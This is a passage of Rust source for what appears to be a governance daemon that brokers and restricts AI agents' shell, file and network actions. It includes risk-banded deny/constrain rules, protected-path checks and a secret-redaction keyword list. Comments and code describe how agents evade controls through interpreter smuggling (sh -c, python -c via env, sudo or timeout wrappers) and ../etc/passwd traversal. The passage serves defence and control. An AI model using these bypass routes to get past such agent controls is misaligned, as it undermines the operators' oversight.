/// capping memory so a long-lived — or authenticated-but-hostile — client cannot
/// grow it without bound. At capacity the oldest nonce is evicted (FIFO).
#[derive(Debug, Serialize, Deserialize)]
struct ReplayGuard {
    seen: HashSet<(String, u64)>,
    order: std::collections::VecDeque<(String, u64)>,
    cap: usize,
}

impl ReplayGuard {
    fn load_or_default(path: &std::path::Path, cap: usize) -> Self {
        if path.exists() {
            match std::fs::read_to_string(path) {
                Ok(data) => match serde_json::from_str::<Self>(&data) {
                    Ok(mut guard) => {
                        guard.cap = cap.max(1);
                        guard
                    }
                    Err(_) => Self::with_capacity(cap),
                },
                Err(_) => Self::with_capacity(cap),
            }
        } else {
            Self::with_capacity(cap)
        }
    }

    #[allow(dead_code)]
    fn save_to_path(&self, path: &std::path::Path) -> std::io::Result<()> {
        let json = serde_json::to_string(self).map_err(|e| std::io::Error::new(std::io::ErrorKind::Other, e))?;
        std::fs::write(path, json)
    }

    fn with_capacity(cap: usize) -> Self {
        Self {
            seen: HashSet::new(),
            order: std::collections::VecDeque::new(),
            cap: cap.max(1),
        }
    }

    /// Record a nonce. Returns `true` if it is NEW (not a replay), `false` if it
    /// has been seen within the current bounded window.
    fn observe(&mut self, key: (String, u64)) -> bool {
        if self.seen.contains(&key) {
            return false;
        }
        if self.order.len() >= self.cap {
            if let Some(evicted) = self.order.pop_front() {
                self.seen.remove(&evicted);
            }
        }
        self.seen.insert(key.clone());
        self.order.push_back(key);
        true
    }

    #[cfg(test)]
    fn len(&self) -> usize {
        debug_assert_eq!(self.seen.len(), self.order.len());
        self.order.len()
    }
}

fn runtime_policy_denial(
    runtime_policy: &RuntimePolicy,
    proposal: &ClientProposal,
    observation: &ObservationRecord,
    execute_requested: bool,
) -> Option<String> {
    if runtime_policy.deny_root_peers && observation.uid == 0 {
        return Some("peer_uid_0_denied".to_string());
    }

    if !runtime_policy.allowed_peer_uids.is_empty()
        && !runtime_policy.allowed_peer_uids.contains(&observation.uid)
    {
        return Some(format!("peer_uid_not_allowed:{}", observation.uid));
    }

    if runtime_policy.require_brokered_execution
        && proposal.proposed_action.is_some()
        && !execute_requested
    {
        return Some("brokered_execution_required".to_string());
    }

    if runtime_policy.require_sandbox_namespace {
        let self_pid_ns = governance::get_namespace_inode(std::process::id(), "pid");
        let self_net_ns = governance::get_namespace_inode(std::process::id(), "net");

        let peer_pid_ns = match observation.namespace_pid_inode {
            Some(ns) => ns,
            None => return Some("peer_pid_namespace_unobserved".to_string()),
        };
        let peer_net_ns = match observation.namespace_net_inode {
            Some(ns) => ns,
            None => return Some("peer_net_namespace_unobserved".to_string()),
        };

        if self_pid_ns == Some(peer_pid_ns) {
            return Some("peer_not_pid_sandboxed".to_string());
        }
        if self_net_ns == Some(peer_net_ns) {
            return Some("peer_not_network_sandboxed".to_string());
        }
    }

    None
}

fn agent_uid_binding_allows(agent: &AgentNodePolicy, peer_uid: u32) -> bool {
    agent.allowed_peer_uids.is_empty() || agent.allowed_peer_uids.contains(&peer_uid)
}

async fn execute_sandboxed_shell_command(command: &str) -> serde_json::Value {
    use tokio::process::Command as AsyncCommand;
    use tokio::time::{timeout, Duration};

    let mut cmd = AsyncCommand::new("/bin/sh");
    cmd.arg("-c").arg(command);
    cmd.env_clear();
    cmd.env("PATH", "/usr/local/bin:/usr/bin:/bin");
    cmd.env("HOME", "/tmp");
    cmd.env("TMPDIR", "/tmp");

    #[cfg(target_os = "linux")]
    unsafe {
        cmd.pre_exec(|| {
            // PR_SET_NO_NEW_PRIVS (38): prevent setuid elevation in brokered child worker
            libc::prctl(38, 1, 0, 0, 0);
            Ok(())
        });
    }

    match timeout(Duration::from_secs(10), cmd.output()).await {
        Ok(Ok(output)) => serde_json::json!({
            "executed": output.status.success(),
            "exit_code": output.status.code(),
            "stdout": String::from_utf8_lossy(&output.stdout),
            "stderr": String::from_utf8_lossy(&output.stderr),
        }),
        Ok(Err(err)) => serde_json::json!({
            "executed": false,
            "error": err.to_string(),
        }),
        Err(_) => serde_json::json!({
            "executed": false,
            "error": "BROKER_EXECUTION_TIMEOUT: command exceeded 10-second limit",
        }),
    }
}

async fn execute_broker_action(action: &ProposedAction) -> serde_json::Value {
    match action {
        ProposedAction::ShellCommand { command } => execute_sandboxed_shell_command(command).await,
        ProposedAction::FileWrite { path, contents } => match fs::write(path, contents) {
            Ok(()) => serde_json::json!({
                "executed": true,
                "path": path,
                "bytes_written": contents.len(),
            }),
            Err(err) => serde_json::json!({
                "executed": false,
                "path": path,
                "error": err.to_string(),
            }),
        },
        ProposedAction::NetworkRequest { method, url } => {
            let client = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(10))
                .build();
            match client {
                Ok(c) => {
                    let req = match method.to_uppercase().as_str() {
                        "POST" => c.post(url),
                        "PUT" => c.put(url),
                        "DELETE" => c.delete(url),
                        "HEAD" => c.head(url),
                        _ => c.get(url),
                    };
                    match req.send().await {
                        Ok(resp) => {
                            let status = resp.status().as_u16();
                            let text = resp.text().await.unwrap_or_default();
                            serde_json::json!({
                                "executed": true,
                                "status": status,
                                "method": method,
                                "url": url,
                                "body": text,
                            })
                        }
                        Err(err) => serde_json::json!({
                            "executed": false,
                            "method": method,
                            "url": url,
                            "error": err.to_string(),
                        }),
                    }
                }
                Err(err) => serde_json::json!({
                    "executed": false,
                    "method": method,
                    "url": url,
                    "error": err.to_string(),
                }),
            }
        }
    }
}

fn redact_output_string(s: &str) -> String {
    let mut text = s.to_string();
    let keywords = [
        "ghp_",
        "AKIA",
        "sk-",
        "-----BEGIN PRIVATE KEY-----",
        "bearer ",
    ];
    for kw in keywords {
        if let Some(pos) = text.find(kw) {
            let end = text[pos..]
                .find(|c: char| c.is_whitespace() || c == '"' || c == '\n' || c == '\'')
                .map(|len| pos + len)
                .unwrap_or(text.len());
            let target = &text[pos..end];
            text = text.replace(target, "[REDACTED_SECRET]");
        }
    }
    text
}

fn parse_socket_mode(raw: &str) -> Result<u32> {
    let trimmed = raw.trim();
    let without_prefix = trimmed.strip_prefix("0o").unwrap_or(trimmed);
    u32::from_str_radix(without_prefix, 8)
        .map_err(|err| anyhow::anyhow!("invalid --socket-mode {raw:?}: {err}"))
}

fn remove_stale_unix_socket(socket_path: &str) -> Result<()> {
    let path = Path::new(socket_path);
    let metadata = match fs::symlink_metadata(path) {
        Ok(metadata) => metadata,
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => return Ok(()),
        Err(err) => return Err(err.into()),
    };

    if !metadata.file_type().is_socket() {
        anyhow::bail!(
            "refusing to remove non-socket at --socket-path {}",
            path.display()
        );
    }

    fs::remove_file(path)?;
    Ok(())
}

// ---------------------------------------------------------------------------
// Policy decision (mid-band CONSTRAIN + hard ceiling)
// ---------------------------------------------------------------------------

pub(crate) fn policy_decision(
    assessment: &RiskAssessment,
    policy: &PolicyConfig,
) -> PolicyDecision {
    // Fail closed on non-finite risk/trust: a NaN compares false against every
    // bound, so without this guard a NaN `fused_risk` would slip past the
    // ceiling check below and be ALLOWed. Non-finite values never represent a
    // safe action, so they are denied.
    if !assessment.fused_risk.is_finite() || !assessment.trust_score.is_finite() {
        return PolicyDecision::deny("non_finite_risk_signal", assessment);
    }
    // Hard deny: risk above ceiling or trust below floor.
    if assessment.fused_risk > policy.upper_safety_boundary {
        return PolicyDecision::deny("risk_ceiling_exceeded", assessment);
    }
    if assessment.trust_score < policy.minimum_trust_score {
        return PolicyDecision::deny("trust_floor_breached", assessment);
    }
    // CONSTRAIN band: from 40% of the ceiling up to the ceiling itself. Anything
    // ABOVE the ceiling was already hard-denied above, so every remaining action at
    // or over the 40% floor gets guardrails (rate limit, output cap, and — for the
    // upper portion — output redaction).
    //
    // JG-RT-PD1: the upper bound used to be 0.75*ceiling, which let the HIGHEST
    // sub-ceiling band [0.75*ceiling, ceiling] fall through to an UNCONSTRAINED
    // allow — a non-monotonic inversion where the riskiest permitted actions got
    // the fewest guardrails (no rate limit, no output cap, no redaction). The band
    // now extends to the ceiling so restriction increases monotonically with risk.
    // The redaction threshold is unchanged (0.75*0.85*ceiling), so behaviour below
    // 0.75*ceiling is identical to before; only the high band flips allow→constrain.
    let constrain_lower = policy.upper_safety_boundary * 0.40;
    let redact_threshold = policy.upper_safety_boundary * 0.75 * 0.85;
    if assessment.fused_risk >= constrain_lower {
        let constraints = ConstraintSet {
            redact_output: assessment.fused_risk >= redact_threshold,
            rate_limit_rps: Some(5),
            allowed_network_destinations: vec![],
            output_byte_limit: Some(65_536),
        };
        return PolicyDecision::constrain("mid_band_risk_constrained", assessment, constraints);
    }
    PolicyDecision::allow(assessment)
}

pub(crate) fn is_enforcement_target(path: &str) -> bool {
    path_is_governed(path)
}

pub(crate) fn is_path_in_test_scope(path: &str) -> bool {
    let path = path.trim();
    if path.is_empty() {
        return false;
    }

    if path.starts_with("/usr/")
        || path.starts_with("/bin/")
        || path.starts_with("/lib/")
        || path.starts_with("/etc/")
    {
        return false;
    }

    path.starts_with("/tmp/jinnguard-test/")
        || path.starts_with("/var/tmp/jinnguard-test/")
        || home_jinnguard_test_path(path)
}

fn is_protected_system_path(path: &str) -> bool {
    let path = path.trim();
    path.starts_with("/etc/")
        || path.starts_with("/sys/")
        || path.starts_with("/proc/")
        || path.starts_with("/root/")
        || path.starts_with("/boot/")
}

// Exercised by the kernel_telemetry LSM verdict path and unit tests; dead in
// the default user-space-only bin build.
#[allow(dead_code)]
fn is_trusted_process(request: &LsmRequest) -> bool {
    let path = request.process_path.as_deref().unwrap_or("");

    path.starts_with("/usr/bin/cargo")
        || path.starts_with("/usr/bin/rustc")
        || path.starts_with("/usr/bin/bash")
        || path.starts_with("/bin/bash")
        || path.starts_with("/bin/sh")
        || path.starts_with("/usr/bin/dash")
        || path.starts_with("/bin/dash")
        || path.starts_with("/usr/bin/env")
        || path.starts_with("/usr/bin/patch")
        || path.starts_with("/bin/patch")
}

fn home_jinnguard_test_path(path: &str) -> bool {
    let Some(rest) = path.strip_prefix("/home/") else {
        return false;
    };
    let Some((_user, suffix)) = rest.split_once('/') else {
        return false;
    };
    suffix.starts_with("jinnguard-test/")
}

// ---------------------------------------------------------------------------
// Operator-configured enforcement scope (M3).
//
// The built-in scope (`is_path_in_test_scope`) only governs the test sandbox,
// which is why kernel enforcement was effectively a no-op outside tests.
// Operators extend governance to real agent working roots via policy
// `enforcement_scope.governed_path_prefixes`. Two independent guards make it
// structurally impossible to widen enforcement onto the host's own critical
// paths (anti-lockout): forbidden prefixes are dropped when the scope is
// installed, AND base-system paths are re-excluded at every lookup. The model
// is additive — an empty config preserves the previous behavior exactly.
// ---------------------------------------------------------------------------

static GOVERNED_SCOPE_PREFIXES: std::sync::OnceLock<std::sync::RwLock<Vec<String>>> =
    std::sync::OnceLock::new();

fn governed_scope_cell() -> &'static std::sync::RwLock<Vec<String>> {
    GOVERNED_SCOPE_PREFIXES.get_or_init(|| std::sync::RwLock::new(Vec::new()))
}

/// Base-system locations that may never be placed under enforcement scope.
fn is_base_system_path(path: &str) -> bool {
    let p = path.trim();
    const DIRS: &[&str] = &[
        "/usr", "/bin", "/sbin", "/lib", "/lib64", "/etc", "/boot", "/sys", "/proc", "/dev", "/run",
    ];
    DIRS.iter()
        .any(|d| p == *d || p.starts_with(&format!("{d}/")))
}

/// A governed-scope prefix is rejected if it is relative, empty, or would place
/// a base-system path under enforcement.
fn is_forbidden_scope_prefix(prefix: &str) -> bool {
    let trimmed = prefix.trim();
    let normalized = trimmed.trim_end_matches('/');
    normalized.is_empty() || !trimmed.starts_with('/') || is_base_system_path(normalized)
}

/// Install operator-configured governed prefixes, dropping any that are
/// relative, empty, or under a base-system path. Returns the prefixes actually
/// installed. Called on initial load and on every hot-reload via
/// `load_policy_from_path`, so the global always matches the active policy.
pub(crate) fn set_governed_scope_prefixes(raw: &[String]) -> Vec<String> {
    let mut installed = Vec::new();
    for prefix in raw {
        if is_forbidden_scope_prefix(prefix) {
            eprintln!(
                "[policy] rejecting enforcement_scope prefix {prefix:?}: base-system or \
                 malformed paths cannot be governed (anti-lockout)"
            );
            continue;
        }
        installed.push(prefix.trim().trim_end_matches('/').to_string());
    }
    let mut guard = governed_scope_cell().write().unwrap();
    *guard = installed.clone();
    installed
}

fn path_matches_governed_prefix(path: &str) -> bool {
    let path = path.trim();
    if path.is_empty() {
        return false;
    }
    let guard = governed_scope_cell().read().unwrap();
    guard
        .iter()
        .any(|prefix| path == prefix || path.starts_with(&format!("{prefix}/")))
}

/// True when `path` is subject to Jinn Guard enforcement: the built-in test
/// scope OR an operator-configured governed prefix. Base-system paths are never
/// governed, regardless of configuration — this is the second anti-lockout
/// guard and it dominates the operator-supplied prefix list.
pub(crate) fn path_is_governed(path: &str) -> bool {
    if is_path_in_test_scope(path) {
        return true;
    }
    if is_base_system_path(path) || is_protected_system_path(path) {
        return false;
    }
    path_matches_governed_prefix(path)
}

// ---------------------------------------------------------------------------
// Adaptive enforcement with deterministic floors (M6).
//
// Repeat offenders are progressively tightened: each hard denial raises an
// agent's effective risk on subsequent requests, trending it toward
// CONSTRAIN/DENY. The adaptation is deterministic (a pure function of the
// offense count), bounded (a hard cap so it cannot run away), and TIGHTEN-ONLY
// (the penalty is non-negative and never decays, so the system can never adapt
// its way into *less* enforcement). It applies only to agent risk scoring on
// the authenticated proposal path; operator-immune and out-of-scope decisions
// are made earlier and are never affected.
// ---------------------------------------------------------------------------

static AGENT_OFFENSE_COUNTS: std::sync::OnceLock<std::sync::Mutex<HashMap<String, u32>>> =
    std::sync::OnceLock::new();

/// Risk added per prior offense, and the hard ceiling on adaptive penalty.
const ADAPTIVE_PENALTY_PER_OFFENSE: f64 = 8.0;
const ADAPTIVE_PENALTY_CAP: f64 = 40.0;

fn agent_offense_cell() -> &'static std::sync::Mutex<HashMap<String, u32>> {
    AGENT_OFFENSE_COUNTS.get_or_init(|| std::sync::Mutex::new(HashMap::new()))
}

/// Deterministic, bounded, non-negative adaptive risk penalty for an agent's
/// prior offenses. Same offense count always yields the same penalty, the value
/// never decreases as offenses rise, and it is capped so adaptation cannot
/// escalate without bound.
fn adaptive_risk_penalty(offenses: u32) -> f64 {
    (offenses as f64 * ADAPTIVE_PENALTY_PER_OFFENSE).min(ADAPTIVE_PENALTY_CAP)
}

fn current_agent_offenses(agent_key: &str) -> u32 {
    *agent_offense_cell()
        .lock()
        .unwrap()
        .get(agent_key)
        .unwrap_or(&0)
}

/// Record one hard denial against an agent (a tighten-only signal). Returns the
/// new cumulative offense count.
fn record_agent_offense(agent_key: &str) -> u32 {
    let mut guard = agent_offense_cell().lock().unwrap();
    let count = guard.entry(agent_key.to_string()).or_insert(0);
    *count = count.saturating_add(1);
    *count
}

/// Apply the adaptive reputation penalty to an assessment in place. Tighten-only:
/// it can only raise risk and lower trust, never the reverse.
fn apply_adaptive_penalty(assessment: &mut RiskAssessment, offenses: u32) {
    let penalty = adaptive_risk_penalty(offenses);
    if penalty <= 0.0 {
        return;
    }
    assessment.observed_risk = (assessment.observed_risk + penalty).min(99.0);
    assessment.fused_risk = assessment
        .fused_risk
        .max(assessment.observed_risk)
        .min(99.0);
    assessment.trust_score = (100.0 - assessment.fused_risk).clamp(0.0, 100.0);
    assessment
        .reasons
        .push(format!("adaptive_reputation_penalty:offenses={offenses}"));
}

pub(crate) fn protected_resource_reference(value: &str) -> bool {
    let value = value.trim();
    if value.is_empty() {
        return false;
    }

    for prefix in ["/etc", "/usr", "/bin", "/lib"] {
        if value == prefix
            || value
                .strip_prefix(prefix)
                .is_some_and(|suffix| suffix.starts_with('/'))
        {
            return true;
        }
    }

    // Catch explicit traversal attempts such as ../../../etc/passwd in broker
    // proposals without trying to normalize arbitrary shell syntax.
    value.starts_with("etc/")
        || value.starts_with("usr/")
        || value.starts_with("bin/")
        || value.starts_with("lib/")
        || value.contains("/etc/")
        || value.contains("/usr/")
        || value.contains("/bin/")
        || value.contains("/lib/")
}

pub(crate) fn intent_is_dangerous(intent: &str) -> bool {
    let intent = intent.to_ascii_lowercase();
    [
        "write", "delete", "unlink", "remove", "exec", "shell", "command", "spawn", "run",
        "network", "connect",
    ]
    .iter()
    .any(|needle| intent.contains(needle))
}

// ---------------------------------------------------------------------------
// Interpreter-bypass mitigation (M4 / JG-ADV-2026-001).
//
// An agent permitted to run one binary can smuggle arbitrary execution through
// an interpreter (sh -c, python -c, etc.). On the broker/proposal path we have
// the agent's identity and executable allowlist, so we can deny interpreter
// invocations that are not explicitly allowlisted. This does not touch the
// operator: it only applies to agents that already carry an executable
// allowlist (explicit governance); unconstrained agents are unaffected.
// ---------------------------------------------------------------------------

const KNOWN_INTERPRETERS: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ksh", "fish", "csh", "tcsh", "python", "python2", "python3",
    "perl", "ruby", "node", "nodejs", "php", "lua", "tclsh", "awk", "gawk", "Rscript", "pwsh",
];

fn binary_basename(token: &str) -> &str {
    Path::new(token.trim())
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or_else(|| token.trim())
}

/// If `token` names a known interpreter, return its basename.
fn interpreter_name(token: &str) -> Option<&'static str> {
    let base = binary_basename(token);
    KNOWN_INTERPRETERS.iter().copied().find(|i| *i == base)
}

/// Strip one layer of surrounding single/double quotes and whitespace.
fn unquote(token: &str) -> &str {
    let t = token.trim();
    let t = t.strip_prefix(['"', '\'']).unwrap_or(t);
    t.strip_suffix(['"', '\'']).unwrap_or(t)
}

/// A leading `NAME=value` shell environment assignment — not a command to run.
/// `FOO=bar python3 -c ...` executes `python3`, not `FOO=bar`.
fn is_env_assignment(token: &str) -> bool {
    match token.find('=') {
        None | Some(0) => false,
        Some(eq) => {
            let name = &token[..eq];
            name.chars()
                .next()
                .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
        }
    }
}

/// A bare numeric / duration positional argument to an exec wrapper (e.g.
/// `timeout 5`, `timeout 5s`, `nice -n 10`) — never a command head, so it is
/// skipped when resolving the wrapped command.
fn is_numeric_arg(token: &str) -> bool {
    let stripped = token.trim_end_matches(['s', 'm', 'h', 'd']);
    !stripped.is_empty() && stripped.chars().all(|c| c.is_ascii_digit())
}

/// Exec wrappers that run a *following* command, so the real interpreter is a
/// later token: `env python3 -c`, `timeout 5 bash -c`, `sudo nice perl …`,
/// `nohup ruby …`. Each consumes its own leading flags / `NAME=val` / numeric
/// args before the wrapped command head.
const COMMAND_WRAPPERS: &[&str] = &[
    "env",
    "timeout",
    "nohup",
    "nice",
    "ionice",
    "stdbuf",
    "setsid",
    "time",
    "xargs",
    "sudo",
    "doas",
    "command",
    "exec",
    "chroot",
    "unshare",
    "flock",
    "watch",
    "eatmydata",
    "proxychains",
    "strace",
    "ltrace",
];

/// Resolve the effective command head of a single command segment: skip leading
/// `NAME=value` environment assignments and known exec wrappers (and each
/// wrapper's own option / `NAME=val` args) so `env FOO=1 python3 -c` and
/// `sudo -n nice bash -c` both resolve to the wrapped interpreter basename.
fn effective_command_head<'a>(tokens: &[&'a str]) -> Option<&'a str> {
    let mut i = 0;
    loop {
        while i < tokens.len() && is_env_assignment(unquote(tokens[i])) {
            i += 1;
        }
        let base = binary_basename(unquote(tokens.get(i)?));
        if COMMAND_WRAPPERS.contains(&base) {
            i += 1;
            while i < tokens.len() {
                let a = unquote(tokens[i]);
                if a.starts_with('-') || is_env_assignment(a) || is_numeric_arg(a) {
                    i += 1;
                } else {
                    break;
                }
            }
            // Re-resolve: the wrapped head may itself be another wrapper.
            continue;
        }
        return Some(base);
    }
}

/// Split a shell command into top-level command segments, honoring single- and
/// double-quoted regions (a `;`/`|`/`&` inside a quoted argument does NOT start
/// a new command, so a literal string argument is never mistaken for an
/// interpreter invocation) and descending into one level of command
/// substitution (`$(...)`, backticks) except inside single quotes, where the
/// shell suppresses substitution.
fn shell_command_segments(command: &str) -> Vec<String> {
    let mut segments = Vec::new();
    let mut cur = String::new();
    let mut chars = command.chars().peekable();
    let mut in_single = false;
    let mut in_double = false;
    let flush = |cur: &mut String, out: &mut Vec<String>| {
        if !cur.trim().is_empty() {
            out.push(std::mem::take(cur));
        } else {
            cur.clear();
        }
    };
    while let Some(c) = chars.next() {
        if in_single {
            if c == '\'' {
                in_single = false;
            }
            cur.push(c);
            continue;
        }
        match c {
            '\'' => {
                in_single = true;
                cur.push(c);
            }
            '"' => {
                in_double = !in_double;
                cur.push(c);
            }
            '`' => {
                let mut inner = String::new();
                for n in chars.by_ref() {
                    if n == '`' {
                        break;
                    }
                    inner.push(n);
                }
                segments.extend(shell_command_segments(&inner));
            }
            '$' if chars.peek() == Some(&'(') => {
                chars.next(); // consume '('
                let mut depth = 1u32;
                let mut inner = String::new();
                for n in chars.by_ref() {
                    match n {
                        '(' => {
                            depth += 1;
                            inner.push(n);
                        }
                        ')' => {
                            depth -= 1;
                            if depth == 0 {
                                break;
                            }
                            inner.push(n);
                        }
                        _ => inner.push(n),
                    }
                }
                segments.extend(shell_command_segments(&inner));
            }
            ';' | '\n' | '|' | '&' if !in_double => flush(&mut cur, &mut segments),
            _ => cur.push(c),
        }
    }
    flush(&mut cur, &mut segments);
    segments
}

/// Every known interpreter invoked anywhere in a shell command — walking command
/// separators, leading env-assignments, exec wrappers, and one level of command
/// substitution. Defence-in-depth over the naive first-token check; on
/// enterprise builds the kernel bprm-exec allowlist (`jg_bprm_check_security`)
/// remains the authority, this is the userspace mediation layer (JG-RT-M4a).
fn interpreters_in_command(command: &str) -> Vec<&'static str> {
    let mut found: Vec<&'static str> = Vec::new();
    for segment in shell_command_segments(command) {
        let tokens: Vec<&str> = segment.split_whitespace().collect();
        if let Some(name) = effective_command_head(&tokens).and_then(interpreter_name) {
            if !found.contains(&name) {
                found.push(name);
            }
        }
    }
    found
}

/// Deny reason when a governed agent (one with an explicit executable
/// allowlist) invokes an interpreter that is not on that allowlist. Returns
/// `None` for unconstrained agents (no allowlist) or when every invoked
/// interpreter is explicitly allowed.
fn interpreter_bypass_denied(
    node: Option<&AgentNodePolicy>,
    action: Option<&ProposedAction>,
) -> Option<String> {
    let node = node?;
    if node.allowed_executables.is_empty() {
        return None;
    }
    let command = match action? {
        ProposedAction::ShellCommand { command } => command,
        _ => return None,
    };
    for interpreter in interpreters_in_command(command) {
        let explicitly_allowed = node
            .allowed_executables
            .iter()
            .any(|allowed| allowed == interpreter || binary_basename(allowed) == interpreter);
        if !explicitly_allowed {
            return Some(format!("interpreter_not_allowed:{interpreter}"));
        }
    }
    None
}

fn proposed_action_references_protected_resource(action: &ProposedAction) -> bool {
    match action {
        ProposedAction::FileWrite { path, .. } => protected_resource_reference(path),
        ProposedAction::ShellCommand { command } => protected_resource_reference(command),
        ProposedAction::NetworkRequest { url, .. } => protected_resource_reference(url),
    }
}

fn json_references_protected_resource(value: &Value) -> bool {
    match value {
        Value::String(s) => protected_resource_reference(s),
        Value::Array(values) => values.iter().any(json_references_protected_resource),
        Value::Object(map) => map.values().any(json_references_protected_resource),
        _ => false,
    }
}

pub(crate) fn explicit_protected_resource_attack(
    intent: Option<&str>,
    proposed_action: Option<&ProposedAction>,
    raw_payload: Option<&Value>,
    resource_path: Option<&str>,
) -> Option<&'static str> {
    if proposed_action
        .as_ref()
        .is_some_and(|action| proposed_action_references_protected_resource(action))
    {
        return Some("protected_resource_proposed_action");
    }

    let dangerous_intent = intent.is_some_and(intent_is_dangerous);
    let protected_resource = resource_path.is_some_and(protected_resource_reference)
        || raw_payload.is_some_and(json_references_protected_resource);

    if dangerous_intent && protected_resource {
        return Some("protected_resource_intent");
    }

    None
}

pub(crate) fn requires_intent_aware_enforcement(
    proposal: &ClientProposal,
    raw_payload: &Value,
    risk_floor: f64,
) -> bool {
    proposal.proposed_action.is_some()
        || proposal
            .intent_name
            .as_deref()
            .is_some_and(intent_is_dangerous)
        || proposal
            .action_risk_score
            .is_some_and(|risk| risk >= risk_floor)
        || json_references_protected_resource(raw_payload)
}

fn proposal_enforcement_path<'a>(
    proposal: &'a ClientProposal,
    raw_payload: &'a Value,
    observation: &'a ObservationRecord,
) -> Option<&'a str> {
    if let Some(action) = proposal.proposed_action.as_ref() {
        match action {
            ProposedAction::ShellCommand { command } => {
                if !command.trim().is_empty() {
                    return Some(command.as_str());
                }
            }
            ProposedAction::FileWrite { path, .. } => {
                if !path.trim().is_empty() {
                    return Some(path.as_str());
                }
            }
            ProposedAction::NetworkRequest { .. } => {}
        }
    }

    for key in ["path", "resource", "target", "file_path", "executable"] {
        if let Some(path) = raw_payload
            .get(key)
            .and_then(|value| value.as_str())
            .filter(|value| !value.trim().is_empty())
        {
            return Some(path);
        }
    }

    observation.executable_path.as_deref()
}

fn outside_scope_assessment(path: &str) -> RiskAssessment {
    RiskAssessment {
        observed_risk: 0.0,
        semantic_risk: 0.0,
        topology_risk: 0.0,
        declared_risk: Some(0.0),
        fused_risk: 0.0,
        trust_score: 100.0,
        reasons: vec![format!("outside_enforcement_scope:{path}")],
    }
}

fn emit_daemon_decision_explanation(
    decision: &str,
    reason: &str,
    policy_name: &str,
    source: &str,
    proposal: Option<&ClientProposal>,
    agent_id: Option<&str>,
    assessment: Option<&RiskAssessment>,
) {
    explainability::emit_explanation_if_enabled(|| {
        let mut risk_reasons = assessment
            .map(|risk| risk.reasons.clone())
            .unwrap_or_default();
        risk_reasons.push(reason.to_string());

        explainability::build_explanation(
            explainability::ExplanationEvent {
                action_type: explanation_action_type(proposal, reason),
                resource: explanation_resource(proposal),
                source: Some(source.to_string()),
                agent_id: agent_id.map(str::to_string),
                intent: proposal.and_then(|p| p.intent_name.clone()),
                decision: decision.to_string(),
                reason: Some(reason.to_string()),
                enforcement_layer: "daemon".to_string(),
            },
            explainability::ExplanationPolicy {
                name: policy_name.to_string(),
            },
            explainability::ExplanationRiskEval {
                risk_score: assessment
                    .map(|risk| risk.fused_risk)
                    .or_else(|| proposal.and_then(|p| p.action_risk_score))
                    .unwrap_or(0.0),
                reasons: risk_reasons,
            },
        )
    });
}

fn emit_policy_decision_explanation(
    decision: &PolicyDecision,
    source: &str,
    proposal: &ClientProposal,
    agent_id: Option<&str>,
    assessment: &RiskAssessment,
) {
    let decision_label = if decision.is_allow() {
        "ALLOW"
    } else if decision.is_constrain() {
        "CONSTRAIN"
    } else {
        "DENY"
    };

    emit_daemon_decision_explanation(
        decision_label,
        &decision.reason,
        "runtime_governance",
        source,
        Some(proposal),
        agent_id,
        Some(assessment),
    );
}

fn explanation_action_type(proposal: Option<&ClientProposal>, fallback: &str) -> String {
    if let Some(action) = proposal.and_then(|p| p.proposed_action.as_ref()) {
        return match action {
            ProposedAction::ShellCommand { .. } => "shell_command".to_string(),
            ProposedAction::FileWrite { .. } => "file_write".to_string(),
            ProposedAction::NetworkRequest { .. } => "network_request".to_string(),
        };
    }

    proposal
        .and_then(|p| p.intent_name.clone())
        .unwrap_or_else(|| fallback.to_string())
}

fn explanation_resource(proposal: Option<&ClientProposal>) -> Option<String> {
    if let Some(action) = proposal.and_then(|p| p.proposed_action.as_ref()) {
        return Some(match action {
            ProposedAction::ShellCommand { command } => command.clone(),
            ProposedAction::FileWrite { path, .. } => path.clone(),
            ProposedAction::NetworkRequest { url, .. } => url.clone(),
        });
    }

    proposal.and_then(|p| p.intent_name.clone())
}

#[cfg(feature = "kernel_telemetry")]
fn emit_lsm_decision_explanation(request: &LsmRequest, verdict: Verdict) {
    explainability::emit_explanation_if_enabled(|| {
        let denied = matches!(verdict, Verdict::Deny);
        let decision = if denied { "DENY" } else { "ALLOW" };
        let reason = if denied {
            "kernel_policy_map_deny"
        } else {
            "kernel_policy_map_allow"
        };

        explainability::build_explanation(
            explainability::ExplanationEvent {
                action_type: format!("{:?}", request.req_type).to_ascii_lowercase(),
                resource: Some(request.effective_path().to_string()),
                source: Some(format!("pid={}", request.pid)),
                agent_id: None,
                intent: None,
                decision: decision.to_string(),
                reason: Some(reason.to_string()),
                enforcement_layer: "kernel".to_string(),
            },
            explainability::ExplanationPolicy {
                name: "kernel_lsm_policy".to_string(),
            },
            explainability::ExplanationRiskEval {
                risk_score: if denied { 100.0 } else { 0.0 },
                reasons: vec![reason.to_string()],
            },
        )
    });
}

// ---------------------------------------------------------------------------
// Peer credentials (SO_PEERCRED)
// ---------------------------------------------------------------------------

struct PeerCredentials {
    pid: u32,
    uid: u32,
    gid: u32,
}

fn get_socket_peer_credentials(stream: &tokio::net::UnixStream) -> Option<PeerCredentials> {
    let fd = stream.as_raw_fd();
    unsafe {
        let mut ucred = libc::ucred {
            pid: 0,
            uid: 0,
            gid: 0,
        };
        let mut len = std::mem::size_of::<libc::ucred>() as libc::socklen_t;
        if libc::getsockopt(
            fd,
            libc::SOL_SOCKET,
            libc::SO_PEERCRED,
            &mut ucred as *mut _ as *mut libc::c_void,
            &mut len,
        ) == 0
        {
            Some(PeerCredentials {
                pid: ucred.pid as u32,
                uid: ucred.uid,
                gid: ucred.gid,
            })
        } else {
            None
        }
    }
}

// ---------------------------------------------------------------------------
// Framed I/O
// ---------------------------------------------------------------------------

const UDS_FRAME_READ_TIMEOUT: Duration = Duration::from_secs(5);
const POLICY_REFRESH_FETCH_TIMEOUT: Duration = Duration::from_secs(10);
const POLICY_REFRESH_MAX_BODY_BYTES: usize = 4 * 1024 * 1024;

#[derive(Debug)]
enum TimedReadError {
    Io(std::io::Error),
    TimedOut,
}

async fn read_exact_with_timeout<R: AsyncRead + Unpin>(
    stream: &mut R,
    buf: &mut [u8],
    duration: Duration,
) -> Result<(), TimedReadError> {
    match timeout(duration, stream.read_exact(buf)).await {
        Ok(Ok(_)) => Ok(()),
        Ok(Err(err)) => Err(TimedReadError::Io(err)),
        Err(_) => Err(TimedReadError::TimedOut),
    }
}

async fn read_reqwest_text_limited(
    mut response: reqwest::Response,
    limit: usize,
